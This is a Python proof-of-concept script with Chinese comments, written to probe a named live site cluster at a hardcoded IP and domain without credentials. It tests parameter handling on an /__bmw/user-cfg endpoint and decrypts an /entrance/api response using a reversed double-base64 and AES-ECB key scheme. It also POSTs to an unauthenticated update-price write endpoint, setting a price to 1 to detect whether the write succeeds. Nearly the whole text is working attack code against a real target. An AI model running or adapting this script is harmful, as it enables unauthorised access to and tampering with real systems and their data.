#!/usr/bin/env python3
# bmw 站群前端 /__bmw 命名空间判型脚本（零凭据）
# 用法: python3 poc.py [IP] [HOST]   默认 IP=8.216.58.205 HOST=bmw9899.com
import sys, json, base64, hashlib, subprocess, time
from Crypto.Cipher import AES
IP   = sys.argv[1] if len(sys.argv) > 1 else '8.216.58.205'
HOST = sys.argv[2] if len(sys.argv) > 2 else 'bmw9899.com'
UA   = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'

def curl(path, method='GET', body=None, extra=()):
    c = ['curl', '-s', '--noproxy', '*', '--max-time', '20', '-k',
         '--resolve', f'{HOST}:443:{IP}', '-H', f'Host: {HOST}', '-H', f'User-Agent: {UA}']
    if method != 'GET':
        c += ['-X', method, '-H', 'Content-Type: application/json']
        if body is not None: c += ['-d', json.dumps(body)]
    c += list(extra)
    r = subprocess.run(c + [f'https://{HOST}{path}'], capture_output=True)
    time.sleep(1.6)
    return r.stdout

def dec(body, alias_b64):
    """entrance/api 信封: 双层 base64 + AES-256-ECB, key = md5(alias_b64) 的 32 位 hex"""
    t = body.strip()
    if b'"data"' in t:
        t = t.split(b'"data"')[1].split(b'"')[2]
    d = base64.b64decode(t + b'=' * (-len(t) % 4))
    try:
        d2 = base64.b64decode(d + b'=' * (-len(d) % 4))
        if d2 and len(d2) % 16 == 0: d = d2
    except Exception:
        pass
    k = hashlib.md5(alias_b64.encode()).hexdigest().encode()
    o = AES.new(k, AES.MODE_ECB).decrypt(d[:len(d) // 16 * 16])
    return o.rstrip(b'\x01\x02\x03\x04\x05\x06\x07\x08\x00').decode('utf8', 'replace')

if __name__ == '__main__':
    # 1) alias 维全不吃：应与基线同字节
    base = curl('/__bmw/user-cfg')
    print('[base]', len(base), base[:80])
    for p in ('?alias=Ym13OTk5', '?site=bmw999', '?code=bmw999', f'?host={HOST}'):
        r = curl('/__bmw/user-cfg' + p)
        print('[alias维]', p, len(r), 'SAME' if r == base else 'DIFF')
    # 2) 真入参 u=（只回显，popup 恒定，非 oracle）
    for u in ('bmw999', 'zzqnotexist777'):
        r = curl('/__bmw/user-cfg?u=' + u)
        print('[u=]', u, len(r), r[:200].decode('utf8', 'replace'))
    # 3) entrance/api 密文 -> 解密
    print('[ent]', dec(curl('/entrance/api'), 'Ym13OTk5')[:200])
    # 4) update-price 写口: skip(29B) vs 更新失败(37B) 是唯一分叉判据
    for b in ({'u': 'bmw999', 'price': '1'}, {'username': 'bmw999', 'price': 1}):
        r = curl('/__bmw/update-price', 'POST', b)
        print('[update-price]', b, len(r), r.decode('utf8', 'replace'))